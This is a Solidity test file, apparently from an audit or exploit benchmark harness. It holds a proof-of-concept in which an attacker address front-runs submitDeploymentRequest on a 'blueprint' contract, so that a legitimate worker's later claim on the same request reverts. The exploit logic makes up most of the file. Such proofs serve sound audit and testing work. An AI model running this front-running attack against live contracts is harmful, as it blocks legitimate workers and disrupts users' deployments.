// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_213_L05_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xBEEF);
    address constant LEGIT_WORKER = address(0xCAFE);
    address constant USER = address(0x1234);

    function _createRequest(bytes32 pid, address user) internal returns (bytes32 reqId) {
        vm.prank(user);
        reqId = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Before attack: legitimate worker claims a fresh request
        bytes32 pidA = bytes32(uint256(1));
        bytes32 reqA = _createRequest(pidA, USER);
        bytes memory dataA = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pidA, reqA
        );
        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe("workerClaim", address(blueprint), dataA);
        assertTrue(okBefore, "legit claim before attack should succeed");

        // Attack: attacker claims a fresh request
        bytes32 pidB = bytes32(uint256(2));
        bytes32 reqB = _createRequest(pidB, USER);
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, reqB);

        // After attack: legitimate worker cannot claim the same request
        bytes memory dataB = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pidB, reqB
        );
        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe("workerClaim", address(blueprint), dataB);
        assertFalse(okAfter, "legit claim after attack should revert");
    }
}
